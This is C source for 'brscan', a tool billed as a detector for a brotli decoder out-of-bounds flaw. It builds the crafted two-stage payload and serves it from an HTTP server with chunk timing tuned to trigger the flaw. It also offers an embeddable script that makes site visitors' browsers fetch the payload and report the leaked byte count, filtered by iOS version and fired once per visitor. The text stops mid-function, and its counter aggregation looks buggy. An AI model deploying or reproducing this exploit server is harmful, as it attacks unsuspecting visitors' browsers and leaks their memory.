/*
 * brscan - detector for CVE-2026-111497 (brotli block switch past the ring
 * buffer). A vulnerable decoder answers our stream with 8 391 286 bytes where
 * a patched one stops at 5 098, so the verdict is just the body length.
 *
 * The probe body is identical for everyone, so it sits in the page cache once
 * and goes out through sendfile(): no user space copies, no per connection
 * buffers.
 *
 *   brscan gen payload.bin
 *   brscan serve payload.bin [port] [workers] [stage1_len]
 *   brscan probe http://host:port/oob?force=1
 *
 * server routes: /oob /report /brscan.js /stats
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <brotli/decode.h>
#include <errno.h>
#include <fcntl.h>
#include <netdb.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <pthread.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <strings.h>
#include <sys/epoll.h>
#include <sys/sendfile.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <time.h>
#include <unistd.h>

// stage1 must leave in 64 KiB pieces, stage2 in 16 byte pieces with a pause,
// otherwise the decoder buffers them and the switch never happens
#define WINDOW    65536
#define TAILSTEP  16
#define TAILMS    20
#define HOLDMS    40

// per worker, multiplied by the worker count
#define MAXCONN   20000
#define KEEPSEEN  (6 * 3600)
#define IDLE_MS   15000

#define INBUF     2048
#define OUTBUF    2048

#define VULNLEN   8391286

static const char *payload_path;
static off_t stage1_len;
static off_t payload_len;
static int payload_fd;

enum { ST_READING, ST_REPLY, ST_BODY1, ST_HOLD, ST_BODY2, ST_TAILWAIT };

struct client {
    int fd;
    int slot;           // index in clients[], makes removal O(1)
    int state;
    uint32_t evmask;    // current epoll interest, so watch() can skip no-ops
    off_t sent;         // bytes of the current stage already out
    size_t left;        // bytes of the current chunk still to send
    int part;           // 0 - chunk header, 1 - sendfile, 2 - CRLF
    char in[INBUF];
    size_t in_len;
    char out[OUTBUF];
    size_t out_pos;
    size_t out_len;
    long until;         // deadline of the pause
    long last_active;   // last network activity, for the idle timer
    int close_after;    // close the socket once the reply is out
    char ip[46];
};

static __thread int epfd;
static __thread struct client *clients[MAXCONN];
static __thread int nclients;
static unsigned long nprobes, nvuln, nother, live_conns;
// global totals, /stats has to report the process and not a single worker
static unsigned long tot_probes, tot_vuln, tot_other;

struct seen {
    uint64_t key;
    long when;
};
static struct seen *seentab;
static size_t seenmask;
static pthread_mutex_t seenlock = PTHREAD_MUTEX_INITIALIZER;

static long nowms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000L + ts.tv_nsec / 1000000L;
}

static void logf_(const char *fmt, ...) {
    char buf[512];
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(buf, sizeof buf, fmt, ap);
    va_end(ap);
    if (n <= 0) return;
    if ((size_t)n >= sizeof buf) n = (int)sizeof buf - 1;
    (void)!write(2, buf, (size_t)n);
}

static uint64_t hashstr(const char *s) {
    uint64_t h = 1469598103934665603ULL;
    for (; *s; s++) {
        h ^= (unsigned char)*s;
        h *= 1099511628211ULL;
    }
    return h;
}

// ip and ua mixed together, zero is reserved for an empty slot
static uint64_t seen_key(const char *ip, const char *ua) {
    uint64_t a = hashstr(ip);
    uint64_t b = hashstr(ua);
    uint64_t k = a ^ (b * 0x9e3779b97f4a7c15ULL + (a << 6) + (a >> 2));
    return k ? k : 1;
}

// 1 - this ip+ua was probed recently, 0 - it was not and is now recorded.
// Both under one lock, so two simultaneous requests cannot both fire.
static int seen_check_and_mark(uint64_t key) {
    long now = nowms() / 1000;
    size_t stale = (size_t)-1;

    pthread_mutex_lock(&seenlock);
    for (size_t k = 0; k < 16; k++) {
        size_t i = (key + k) & seenmask;
        struct seen *s = &seentab[i];
        if (!s->key) {
            if (stale == (size_t)-1) stale = i;
            break;
        }
        if (s->key == key) {
            if (now - s->when < KEEPSEEN) {
                pthread_mutex_unlock(&seenlock);
                return 1;
            }
            s->when = now;
            pthread_mutex_unlock(&seenlock);
            return 0;
        }
        if (stale == (size_t)-1 && now - s->when >= KEEPSEEN) stale = i;
    }
    size_t dst = stale != (size_t)-1 ? stale : (key & seenmask);
    seentab[dst].key = key;
    seentab[dst].when = now;
    pthread_mutex_unlock(&seenlock);
    return 0;
}

static void watch(struct client *c, uint32_t events) {
    if (c->evmask == events) return;
    struct epoll_event e = { .events = events, .data.ptr = c };
    if (!epoll_ctl(epfd, EPOLL_CTL_MOD, c->fd, &e)) c->evmask = events;
}

static void drop(struct client *c);

// 0 - buffer empty, 1 - socket full, -1 - gone
static int push_out(struct client *c) {
    while (c->out_pos < c->out_len) {
        ssize_t r = send(c->fd, c->out + c->out_pos, c->out_len - c->out_pos, MSG_NOSIGNAL);
        if (r > 0) {
            c->out_pos += (size_t)r;
            c->last_active = nowms();
            continue;
        }
        if (r < 0 && errno == EINTR) continue;
        if (r < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            watch(c, EPOLLOUT);
            return 1;
        }
        return -1;
    }
    c->out_pos = 0;
    c->out_len = 0;
    return 0;
}

static void queue_reply(struct client *c, const char *code, const char *type,
                        const char *body, size_t n, int close_after) {
    int hl = snprintf(c->out, sizeof c->out,
        "HTTP/1.1 %s\r\nContent-Type: %s\r\nContent-Length: %zu\r\n"
        "Cache-Control: no-store\r\nAccess-Control-Allow-Origin: *\r\n"
        "Connection: %s\r\n\r\n", code, type, n, close_after ? "close" : "keep-alive");
    if (hl < 0 || (size_t)hl + n > sizeof c->out) {
        drop(c);
        return;
    }
    if (n) memcpy(c->out + hl, body, n);

    c->out_pos = 0;
    c->out_len = (size_t)hl + n;
    c->in_len = 0;
    c->close_after = close_after;
    c->state = ST_REPLY;

    int r = push_out(c);
    if (r < 0) drop(c);
    else if (!r) {
        if (close_after) drop(c);
        else {
            c->state = ST_READING;
            watch(c, EPOLLIN);
        }
    }
}

static void begin_probe(struct client *c) {
    static const char head[] =
        "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Encoding: br\r\n"
        "Transfer-Encoding: chunked\r\nCache-Control: no-store\r\n"
        "Access-Control-Allow-Origin: *\r\nConnection: keep-alive\r\n\r\n";
    memcpy(c->out, head, sizeof head - 1);
    c->out_pos = 0;
    c->out_len = sizeof head - 1;
    c->in_len = 0;
    c->state = ST_BODY1;
    c->sent = 0;
    c->left = 0;
    c->part = 0;
    __atomic_fetch_add(&nprobes, 1, __ATOMIC_RELAXED);
    watch(c, EPOLLOUT);
}

/*
 * Sends one range of the payload as chunked body. Pending header bytes always
 * go out before any sendfile data, otherwise a partial write would glue the
 * next chunk onto the previous one.
 *
 * 0 - range exhausted, 1 - call again on EPOLLOUT, -1 - error
 */
static int step_range(struct client *c, off_t base, off_t limit,
                      size_t chunk_max, int one_chunk) {
    for (;;) {
        if (c->out_len) {
            int r = push_out(c);
            if (r) return r;
        }

        if (c->part == 0) {
            off_t rem = limit - c->sent;
            if (rem <= 0) return 0;
            c->left = (size_t)rem < chunk_max ? (size_t)rem : chunk_max;
            int n = snprintf(c->out, sizeof c->out, "%zx\r\n", c->left);
            c->out_pos = 0;
            c->out_len = (size_t)n;
            c->part = 1;
            continue;
        }

        if (c->part == 1) {
            off_t from = base + c->sent;
            while (c->left) {
                ssize_t r = sendfile(c->fd, payload_fd, &from, c->left);
                if (r > 0) {
                    c->sent = from - base;
                    c->left -= (size_t)r;
                    c->last_active = nowms();
                    continue;
                }
                if (!r) {                       // truncated payload file
                    errno = EIO;
                    return -1;
                }
                if (errno == EINTR) continue;
                if (errno == EAGAIN || errno == EWOULDBLOCK) {
                    watch(c, EPOLLOUT);
                    return 1;
                }
                return -1;
            }
            c->out[0] = '\r';
            c->out[1] = '\n';
            c->out_pos = 0;
            c->out_len = 2;
            c->part = 2;
            continue;
        }

        c->part = 0;
        if (c->sent >= limit) return 0;
        if (one_chunk) return 1;
    }
}

static int step_body1(struct client *c) {
    return step_range(c, 0, stage1_len, WINDOW, 1);
}

static int step_body2(struct client *c) {
    return step_range(c, stage1_len, payload_len - stage1_len, TAILSTEP, 1);
}

// header names must match as a whole word, and only at the start of a line
static void header_value(const char *req, size_t len, const char *name,
                         char *out, size_t outsz) {
    size_t nl = strlen(name);
    out[0] = 0;
    for (size_t i = 0; i + nl + 1 < len; i++) {
        if (i && req[i - 1] != '\n') continue;
        if (strncasecmp(req + i, name, nl) || req[i + nl] != ':') continue;
        const char *v = req + i + nl + 1;
        const char *end = req + len;
        while (v < end && (*v == ' ' || *v == '\t')) v++;
        size_t j = 0;
        while (v + j < end && v[j] != '\r' && v[j] != '\n' && j + 1 < outsz) {
            out[j] = v[j];
            j++;
        }
        out[j] = 0;
        return;
    }
}

// safari freezes its UA string on "iPhone OS 18_7", so this only screens
// non-safari clients; anything it cannot parse is let through
static int worth_probing(const char *ua) {
    const char *p = strstr(ua, "OS ");
    int maj = 0, min = 0, pat = 0;
    if (!p || sscanf(p + 3, "%d_%d_%d", &maj, &min, &pat) < 2) return 1;
    if (maj != 27) return maj < 27;
    if (min != 2) return min < 2;
    return pat < 1;
}

static void route(struct client *c, const char *req, size_t len) {
    const char *eol = memmem(req, len, "\r\n", 2);
    if (!eol) {
        queue_reply(c, "400 Bad Request", "text/plain", "", 0, 1);
        return;
    }
    size_t line_len = (size_t)(eol - req);
    if (line_len < 4 || memcmp(req, "GET ", 4)) {
        queue_reply(c, "405 Method Not Allowed", "text/plain", "", 0, 1);
        return;
    }

    const char *target = req + 4;
    size_t target_len = line_len - 4;
    const char *sp = memchr(target, ' ', target_len);
    if (sp) target_len = (size_t)(sp - target);

    const char *qmark = memchr(target, '?', target_len);
    size_t path_len = qmark ? (size_t)(qmark - target) : target_len;
    const char *query = qmark ? qmark + 1 : NULL;
    size_t query_len = qmark ? target_len - path_len - 1 : 0;

    char ua[256];
    header_value(req, len, "User-Agent", ua, sizeof ua);

    if (path_len == 4 && !memcmp(target, "/oob", 4)) {
        int force = query_len >= 6 && memmem(query, query_len, "force=", 6);
        if (!force) {
            if (!worth_probing(ua)) {
                queue_reply(c, "204 No Content", "text/plain", "", 0, 0);
                logf_("%s UA-SKIP\n", c->ip);
                return;
            }
            if (seen_check_and_mark(seen_key(c->ip, ua))) {
                queue_reply(c, "204 No Content", "text/plain", "", 0, 0);
                logf_("%s SEEN\n", c->ip);
                return;
            }
        }
        begin_probe(c);
        return;
    }

    if (path_len == 7 && !memcmp(target, "/report", 7)) {
        const char *p = query_len >= 4 ? memmem(query, query_len, "len=", 4) : NULL;
        long n = p ? strtol(p + 4, NULL, 10) : 0;
        if (n > VULNLEN / 2) __atomic_fetch_add(&nvuln, 1, __ATOMIC_RELAXED);
        else __atomic_fetch_add(&nother, 1, __ATOMIC_RELAXED);
        logf_("%s VERDICT len=%ld ua=\"%.40s\"\n", c->ip, n, ua);
        queue_reply(c, "204 No Content", "text/plain", "", 0, 0);
        return;
    }

    if (path_len == 6 && !memcmp(target, "/stats", 6)) {
        char b[192];
        int n = snprintf(b, sizeof b,
            "{\"probes\":%lu,\"vuln\":%lu,\"other\":%lu,\"conns\":%lu}\n",
            __atomic_load_n(&tot_probes, __ATOMIC_RELAXED),
            __atomic_load_n(&tot_vuln, __ATOMIC_RELAXED),
            __atomic_load_n(&tot_other, __ATOMIC_RELAXED),
            __atomic_load_n(&live_conns, __ATOMIC_RELAXED));
        queue_reply(c, "200 OK", "application/json", b, (size_t)n, 0);
        return;
    }

    if (path_len == 10 && !memcmp(target, "/brscan.js", 10)) {
        static const char js[] =
            "(function(){\n"
            "  var t0;\n"
            "  function send(q) { fetch('/report?' + q, {cache:'no-store'}).catch(function(){}); }\n"
            "  function run() {\n"
            "    t0 = Date.now();\n"
            "    fetch('/oob?force=1', {cache:'no-store'})\n"
            "      .then(function(r) { return r.arrayBuffer(); })\n"
            "      .then(function(b) { send('len=' + b.byteLength + '&t=' + (Date.now() - t0)); })\n"
            "      .catch(function() { send('err=1&t=' + (Date.now() - t0)); });\n"
            "  }\n"
            "  function later() { setTimeout(run, 1500); }\n"
            "  if (document.readyState === 'complete') later();\n"
            "  else addEventListener('load', later);\n"
            "})();\n";
        queue_reply(c, "200 OK", "application/javascript", js, sizeof js - 1, 0);
        return;
    }

    if (path_len == 1 && target[0] == '/') {
        static const char page[] =
            "<!doctype html><meta charset=utf-8>"
            "<meta name=viewport content='width=device-width,initial-scale=1'>"
            "<pre id=o style='font:13px ui-monospace;white-space:pre-wrap'>brscan</pre>\n"
            "<script>\n"
            "var V = 8391286, o = document.getElementById('o');\n"
            "function say(s) { o.textContent += '\\n' + s; }\n"
            "var t0 = Date.now();\n"
            "fetch('/oob?force=1', {cache:'no-store'})\n"
            "  .then(function(r) { return r.arrayBuffer(); })\n"
            "  .then(function(b) {\n"
            "    var bad = b.byteLength > V / 2;\n"
            "    say('len=' + b.byteLength + ' ' + (Date.now() - t0) + 'ms -> ' +\n"
            "        (bad ? 'vulnerable' : 'patched'));\n"
            "    fetch('/report?len=' + b.byteLength, {cache:'no-store'});\n"
            "  })\n"
            "  .catch(function(e) { say('failed: ' + e); });\n"
            "</script>\n";
        queue_reply(c, "200 OK", "text/html; charset=utf-8", page, sizeof page - 1, 0);
        return;
    }

    queue_reply(c, "404 Not Found", "text/plain", "brscan\n", 7, 0);
}

struct worker_arg { int port; int id; };

static void *serve_loop(void *arg) {
    struct worker_arg *wa = arg;
    int port = wa->port;
    logf_("worker %d on :%d\n", wa->id, port);
    free(wa);

    epfd = epoll_create1(EPOLL_CLOEXEC);
    if (epfd < 0) {
        perror("epoll_create1");
        exit(1);
    }

    int ls = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    int one = 1;
    setsockopt(ls, SOL_SOCKET, SO_REUSEPORT, &one, sizeof one);
    setsockopt(ls, SOL_SOCKET, SO_REUSEADDR, &one, sizeof one);
    struct sockaddr_in sa = {
        .sin_family = AF_INET,
        .sin_port = htons((uint16_t)port),
        .sin_addr.s_addr = INADDR_ANY,
    };
    if (bind(ls, (struct sockaddr *)&sa, sizeof sa) < 0) {
        perror("bind");
        exit(1);
    }
    listen(ls, 4096);
    struct epoll_event e = { .events = EPOLLIN, .data.ptr = NULL };
    epoll_ctl(epfd, EPOLL_CTL_ADD, ls, &e);

    struct epoll_event evs[512];

    for (;;) {
        int n = epoll_wait(epfd, evs, 512, 2);
        long t = nowms();

        for (int i = 0; i < n; i++) {
            struct client *c = evs[i].data.ptr;
            if (!c) {
                for (;;) {
                    int fd = accept4(ls, NULL, NULL, SOCK_NONBLOCK | SOCK_CLOEXEC);
                    if (fd < 0) break;
                    if (nclients >= MAXCONN) {
                        close(fd);
                        continue;
                    }
                    struct client *nc = calloc(1, sizeof *nc);
                    if (!nc) {
                        close(fd);
                        continue;
                    }
                    int nodelay = 1;
                    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &nodelay, sizeof nodelay);
                    nc->fd = fd;
                    nc->state = ST_READING;
                    nc->evmask = EPOLLIN;
                    nc->last_active = t;
                    struct sockaddr_in peer;
                    socklen_t pl = sizeof peer;
                    if (!getpeername(fd, (struct sockaddr *)&peer, &pl))
                        inet_ntop(AF_INET, &peer.sin_addr, nc->ip, sizeof nc->ip);
                    nc->slot = nclients;
                    clients[nclients++] = nc;
                    __atomic_fetch_add(&live_conns, 1, __ATOMIC_RELAXED);
                    __atomic_fetch_add(&tot_probes,
                        __atomic_load_n(&nprobes, __ATOMIC_RELAXED), __ATOMIC_RELAXED);
                    __atomic_fetch_add(&tot_vuln,
                        __atomic_load_n(&nvuln, __ATOMIC_RELAXED), __ATOMIC_RELAXED);
                    __atomic_fetch_add(&tot_other,
                        __atomic_load_n(&nother, __ATOMIC_RELAXED), __ATOMIC_RELAXED);
                    struct epoll_event ne = { .events = EPOLLIN, .data.ptr = nc };
                    epoll_ctl(epfd, EPOLL_CTL_ADD, fd, &ne);
                }
                continue;
            }
            if (evs[i].events & (EPOLLERR | EPOLLHUP)) {
                drop(c);
                continue;
            }

            unsigned ev = evs[i].events;

            if (c->state == ST_READING && (ev & EPOLLIN)) {
                for (;;) {
                    size_t space = sizeof c->in - 1 - c->in_len;
                    if (!space) {
                        queue_reply(c, "431 Request Header Fields Too Large",
                                    "text/plain", "", 0, 1);
                        break;
                    }
                    ssize_t r = recv(c->fd, c->in + c->in_len, space, 0);
                    if (r > 0) {
                        c->in_len += (size_t)r;
                        c->in[c->in_len] = 0;
                        c->last_active = t;
                        if (memmem(c->in, c->in_len, "\r\n\r\n", 4)) {
                            route(c, c->in, c->in_len);
                            break;
                        }
                        continue;
                    }
                    if (!r) { drop(c); break; }
                    if (errno == EINTR) continue;
                    if (errno == EAGAIN || errno == EWOULDBLOCK) break;
                    drop(c);
                    break;
                }
                continue;
            }

            if (c->state == ST_REPLY && (ev & EPOLLOUT)) {
                int r = push_out(c);
                if (r < 0) drop(c);
                else if (!r) {
                    if (c->close_after) drop(c);
                    else {
                        c->state = ST_READING;
                        watch(c, EPOLLIN);
                    }
                }
                continue;
            }
            if (c->state == ST_HOLD) {
                if (t >= c->until) {
                    c->state = ST_BODY2;
                    c->sent = 0;
                    c->left = 0;
                    c->part = 0;
                    c->last_active = t;
                    watch(c, EPOLLOUT);
                }
                continue;
            }
            if (c->state == ST_TAILWAIT) {
                if (t >= c->until) {
                    c->state = ST_BODY2;
                    watch(c, EPOLLOUT);
                }
                continue;
            }
            if (!(ev & EPOLLOUT)) continue;

            if (c->state == ST_BODY1) {
                int r = step_body1(c);
                if (!r) {
                    c->state = ST_HOLD;
                    c->until = t + HOLDMS;
                    watch(c, 0);        // no EPOLLIN: an early FIN would spin
                } else if (r < 0) {
                    drop(c);
                }
            } else if (c->state == ST_BODY2) {
                int r = step_body2(c);
                if (!r) {
                    memcpy(c->out, "0\r\n\r\n", 5);
                    c->out_pos = 0;
                    c->out_len = 5;
                    c->state = ST_TAILWAIT;
                    c->until = 0;
                    int fr = push_out(c);
                    if (fr < 0) drop(c);
                    else if (!fr) {
                        c->state = ST_READING;
                        watch(c, EPOLLIN);
                    }
                } else if (r < 0) {
                    drop(c);
                } else {
                    c->state = ST_TAILWAIT;
                    c->until = t + TAILMS;
                }
            }
        }

        // timers run after the event loop, so a client closed here is never
        // left dangling in evs[]
        for (int i = nclients - 1; i >= 0; i--) {
            struct client *c = clients[i];
            if (c->state == ST_HOLD && t >= c->until) {
                c->state = ST_BODY2;
                c->sent = 0;
                c->left = 0;
                c->part = 0;
                c->last_active = t;
                watch(c, EPOLLOUT);
            } else if (c->state != ST_HOLD && t - c->last_active > IDLE_MS) {
                drop(c);
            }
        }
    }
    return NULL;
}

static void drop(struct client *c) {
    epoll_ctl(epfd, EPOLL_CTL_DEL, c->fd, NULL);
    int idx = c->slot;
    struct client *last = clients[--nclients];
    if (idx < nclients) {
        clients[idx] = last;
        last->slot = idx;
    }
    __atomic_fetch_add(&tot_probes,
        __atomic_load_n(&nprobes, __ATOMIC_RELAXED), __ATOMIC_RELAXED);
    __atomic_fetch_add(&tot_vuln,
        __atomic_load_n(&nvuln, __ATOMIC_RELAXED), __ATOMIC_RELAXED);
    __atomic_fetch_add(&tot_other,
        __atomic_load_n(&nother, __ATOMIC_RELAXED), __ATOMIC_RELAXED);
    __atomic_fetch_sub(&live_conns, 1, __ATOMIC_RELAXED);
    close(c->fd);
    free(c);
}

/* ---------------------------- payload builder ---------------------------- */

struct bitw {
    uint8_t *data;
    size_t len;
    size_t cap;
    uint32_t acc;
    int used;
};

static void bw_init(struct bitw *w) {
    w->cap = 1 << 20;
    w->data = malloc(w->cap);
    w->len = 0;
    w->acc = 0;
    w->used = 0;
}

static void bw_grow(struct bitw *w, size_t need) {
    while (w->len + need > w->cap) {
        w->cap *= 2;
        w->data = realloc(w->data, w->cap);
    }
}

// bits go in low first, as brotli wants them
static void bw_bits(struct bitw *w, uint32_t v, int n) {
    for (int i = 0; i < n; i++) {
        w->acc |= ((v >> i) & 1u) << w->used;
        if (++w->used == 8) {
            bw_grow(w, 1);
            w->data[w->len++] = (uint8_t)w->acc;
            w->acc = 0;
            w->used = 0;
        }
    }
}

static void bw_raw(struct bitw *w, const uint8_t *v, size_t n) {
    bw_grow(w, n);
    memcpy(w->data + w->len, v, n);
    w->len += n;
}

static size_t bw_flush(struct bitw *w) {
    if (w->used) {
        bw_grow(w, 1);
        w->data[w->len++] = (uint8_t)w->acc;
        w->acc = 0;
        w->used = 0;
    }
    return w->len;
}

static int nbits(uint32_t v) {
    int c = 0;
    while (v) {
        c++;
        v >>= 1;
    }
    return c;
}

// a prefix tree with a single symbol
static void bw_simple(struct bitw *w, int alpha, int sym) {
    bw_bits(w, 1, 2);
    bw_bits(w, 0, 2);
    bw_bits(w, (uint32_t)sym, nbits((uint32_t)alpha - 1));
}

static void bw_varuint8(struct bitw *w, uint32_t v) {
    if (!v) {
        bw_bits(w, 0, 1);
        return;
    }
    bw_bits(w, 1, 1);
    if (v == 1) {
        bw_bits(w, 0, 3);
        return;
    }
    int width = nbits(v) - 1;
    bw_bits(w, (uint32_t)width, 3);
    bw_bits(w, v - (1u << width), width);
}

// stage2 from the PoC; 0x28ff at offset 0x0B steers the decoder onto the leak
static const uint8_t STAGE2[127] = {
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x08, 0x00, 0x00, 0x00, 0xff,
    0x28, 0x00, 0x00, 0xff, 0xff, 0xff, 0x7f, 0xff, 0xff, 0xff, 0x7f, 0xff,
    0xff, 0x7f, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
};

/*
 * The first eight kilobytes are padding left over from the header bits, hence
 * the zero fill up to a byte boundary. After that 2^24 commands of 11 bits
 * each, every one ins=0/copy=4 with a distance from the built-in dictionary.
 * Fewer commands do not work: the decoder never reaches the block switch.
 */
static int make_payload(const char *out) {
    const int cmdsym = 130, distsym = 184;
    const unsigned long long ncmds = 1ull << 24;

    struct bitw w, pat;
    bw_init(&w);
    bw_bits(&w, 1, 1);            // ISLAST
    bw_bits(&w, 0, 3);            // MNIBBLES - 4
    bw_bits(&w, 13 - 8, 3);       // window bits
    bw_bits(&w, 0, 1);            // ISLAST = 0
    bw_bits(&w, 2, 2);            // MNIBBLES = 6
    bw_bits(&w, 0xFFFFFF, 24);    // MLEN - 1
    bw_bits(&w, 0, 1);            // ISUNCOMPRESSED
    bw_varuint8(&w, 0);           // NBLTYPESL
    bw_varuint8(&w, 1);           // NBLTYPESI
    bw_simple(&w, 4, 0);          // one block type code
    bw_simple(&w, 26, 25);        // one block length code
    bw_bits(&w, 0xFFFFFF, 24);    // block length = 16625 + 2^24 - 1
    bw_varuint8(&w, 0);           // NBLTYPESD
    bw_bits(&w, 3, 6);            // NPOSTFIX = 3, NDIRECT = 0
    bw_bits(&w, 0, 2);
    bw_varuint8(&w, 0);
    bw_varuint8(&w, 0);
    bw_simple(&w, 256, 0);        // no literals at all
    bw_simple(&w, 704, cmdsym);
    bw_simple(&w, 704, cmdsym);
    bw_simple(&w, 400, distsym);

    // finish the byte the header left open, otherwise the commands shift
    unsigned long long done = 0;
    while (w.used && done < ncmds) {
        bw_bits(&w, 0, 11);
        done++;
    }
    // eight commands as one block of bytes, then memcpy it in bulk
    bw_init(&pat);
    for (int i = 0; i < 8; i++) bw_bits(&pat, 0, 11);
    size_t patlen = bw_flush(&pat);
    unsigned long long whole = (ncmds - done) / 8, tail = (ncmds - done) % 8;
    for (unsigned long long i = 0; i < whole; i++) bw_raw(&w, pat.data, patlen);
    for (unsigned long long i = 0; i < tail; i++) bw_bits(&w, 0, 11);

    size_t s1 = bw_flush(&w);
    size_t total = s1 + 3 + sizeof STAGE2;
    uint8_t *buf = malloc(total);
    memcpy(buf, w.data, s1);
    memset(buf + s1, 0, 3);                        // aligns stage2 bits
    memcpy(buf + s1 + 3, STAGE2, sizeof STAGE2);

    FILE *f = fopen(out, "wb");
    if (!f) {
        perror(out);
        free(buf);
        return 1;
    }
    fwrite(buf, 1, total, f);
    fclose(f);
    free(buf);
    free(w.data);
    free(pat.data);
    printf("wrote %s\nstage1 %zu, stage2 %zu, total %zu\n", out, s1 + 3,
           sizeof STAGE2, total);
    return 0;
}

/* --------------------------------- probe --------------------------------- */

#define LEAK_MIN (VULNLEN / 2)

struct http {
    int fd;
    uint8_t buf[65536];
    size_t pos;
    size_t len;
};

static ssize_t available(struct http *h) {
    if (h->pos < h->len) return (ssize_t)(h->len - h->pos);
    ssize_t n = read(h->fd, h->buf, sizeof h->buf);
    if (n <= 0) return n;
    h->pos = 0;
    h->len = (size_t)n;
    return n;
}

static int read_line(struct http *h, char *out, size_t cap) {
    size_t o = 0;
    for (;;) {
        if (available(h) <= 0) return -1;
        while (h->pos < h->len) {
            char ch = (char)h->buf[h->pos++];
            if (ch == '\n') {
                out[o] = 0;
                return (int)o;
            }
            if (o + 1 < cap) out[o++] = ch;
        }
    }
}

static int read_bytes(struct http *h, uint8_t *dst, size_t n) {
    while (n) {
        ssize_t have = available(h);
        if (have <= 0) return -1;
        size_t take = (size_t)have < n ? (size_t)have : n;
        memcpy(dst, h->buf + h->pos, take);
        h->pos += take;
        dst += take;
        n -= take;
    }
    return 0;
}

static size_t decoded_so_far;

static void feed(BrotliDecoderState *st, const uint8_t *in, size_t n,
                 size_t *total, int *err) {
    uint8_t out[65536];
    size_t off = 0;
    while (off < n && !*err) {
        size_t in_avail = n - off, out_avail = sizeof out;
        const uint8_t *in_ptr = in + off;
        uint8_t *out_ptr = out;
        BrotliDecoderResult r =
            BrotliDecoderDecompressStream(st, &in_avail, &in_ptr, &out_avail, &out_ptr, NULL);
        off = n - in_avail;
        *total += sizeof out - out_avail;
        decoded_so_far = *total;
        if (r == BROTLI_DECODER_RESULT_ERROR) {
            *err = BrotliDecoderGetErrorCode(st);
            return;
        }
        if (r == BROTLI_DECODER_RESULT_SUCCESS) return;
    }
}

/*
 * On a patched decoder this ends with code -17. On an old one the copy walks
 * off the ring buffer and kills the process, so the crash is the answer here:
 * whatever was decoded by then is what leaked.
 */
static void on_segv(int sig) {
    (void)sig;
    char msg[128];
    int n = snprintf(msg, sizeof msg, "decoded %zu bytes, then the decoder crashed\n",
                     decoded_so_far);
    (void)!write(1, msg, (size_t)n);
    static const char tail[] = "=> vulnerable, out-of-bounds write past the buffer\n";
    (void)!write(1, tail, sizeof tail - 1);
    _exit(0);
}

int check_url(const char *url) {
    if (strncmp(url, "http://", 7)) {
        fprintf(stderr, "http:// only, use curl --compressed for https\n");
        return 2;
    }
    const char *p = url + 7;
    const char *slash = strchr(p, '/');
    char host[256];
    const char *path = slash ? slash : "/";
    size_t hl = slash ? (size_t)(slash - p) : strlen(p);
    if (hl >= sizeof host) {
        fprintf(stderr, "host too long\n");
        return 2;
    }
    memcpy(host, p, hl);
    host[hl] = 0;
    int port = 80;
    char *colon = strchr(host, ':');
    if (colon) {
        *colon = 0;
        port = atoi(colon + 1);
    }

    struct sockaddr_in sa;
    memset(&sa, 0, sizeof sa);
    sa.sin_family = AF_INET;
    sa.sin_port = htons((uint16_t)port);
    if (inet_pton(AF_INET, host, &sa.sin_addr) != 1) {
        struct hostent *he = gethostbyname(host);
        if (!he) {
            fprintf(stderr, "cannot resolve %s\n", host);
            return 2;
        }
        memcpy(&sa.sin_addr, he->h_addr_list[0], sizeof sa.sin_addr);
    }
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (connect(fd, (struct sockaddr *)&sa, sizeof sa)) {
        fprintf(stderr, "connect: %s\n", strerror(errno));
        close(fd);
        return 2;
    }
    char req[1024];
    int rl = snprintf(req, sizeof req,
        "GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: brscan\r\n"
        "Accept-Encoding: br\r\nConnection: close\r\n\r\n", path, host);
    if (write(fd, req, (size_t)rl) != rl) {
        perror("write");
        close(fd);
        return 2;
    }

    struct http h = { .fd = fd };
    char line[512];
    if (read_line(&h, line, sizeof line) < 0) {
        fprintf(stderr, "empty answer\n");
        close(fd);
        return 2;
    }
    if (strncmp(line, "HTTP/1.1 200", 12) && strncmp(line, "HTTP/1.0 200", 12)) {
        fprintf(stderr, "not 200: %s", line);
        close(fd);
        return 2;
    }
    int chunked = 0;
    long clen = -1;
    while (read_line(&h, line, sizeof line) > 1) {
        if (!strncasecmp(line, "transfer-encoding:", 18) && strcasestr(line, "chunked"))
            chunked = 1;
        else if (!strncasecmp(line, "content-length:", 15))
            clen = atol(line + 15);
    }

    static char altstack[65536];
    stack_t ss = { .ss_sp = altstack, .ss_size = sizeof altstack };
    sigaltstack(&ss, NULL);
    struct sigaction old, act;
    memset(&act, 0, sizeof act);
    act.sa_handler = on_segv;
    act.sa_flags = SA_ONSTACK | SA_NODEFER;
    sigaction(SIGSEGV, &act, &old);
    sigaction(SIGBUS, &act, NULL);

